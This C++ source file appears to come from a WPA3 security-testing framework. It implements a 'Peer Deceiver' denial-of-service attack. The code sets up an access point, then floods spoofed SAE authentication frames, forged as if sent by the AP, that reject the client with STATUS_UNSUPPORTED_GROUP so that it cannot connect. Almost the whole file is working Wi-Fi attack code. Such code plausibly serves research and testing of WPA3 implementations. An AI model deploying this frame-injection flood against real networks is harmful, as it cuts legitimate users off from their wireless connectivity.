#include "attacks/DoS_hard/no_connect/peer_deceiver/peer_deceiver.h"
#include "attacks/DoS_hard/no_connect/no_connect_helpers.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/dot11/mgmt.h"
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
#include "logger/log_util.h"
#include "net_parser/sae_defs.h"
#include "visual/result_helper.h"
using namespace std;
namespace wpa3_tester::peer_deceiver {
void setup_attack(RunStatus &rs) {
	components::setup_AP(rs, "ap");
}
void run_attack(RunStatus &rs) {
	const MacAddr ap_mac = rs.get_actor("ap").get(SK::mac);
	const int injections = no_connect::run_flood_attack(rs,
		"Peer Deceiver: flooding fake SAE rejections (STATUS_UNSUPPORTED_GROUP)",
		[&]() -> frame_raw_t {
			const MacAddr sta_mac = rs.get_actor("client").get(SK::mac);
			auto frame = dot11::make_auth(sta_mac, ap_mac, ap_mac,
				dot11::AUTH_ALG_SAE,
				static_cast<dot11::AuthSeq>(sae_defs::SAE_COMMIT_SEQ),
				static_cast<dot11::Status>(sae_defs::STATUS_UNSUPPORTED_GROUP));
			frame.push_back(sae_defs::SaeGroup::P256);
			frame.push_back(0); // group_id 19 as little-endian uint16_t
			return ensure_radiotap(frame);
		});
	log(LogLevel::INFO, "Attack ended, {} rejections injected", injections);
}
void stats_attack(const RunStatus &rs) {
	no_connect::stats_attack(rs);
}
}
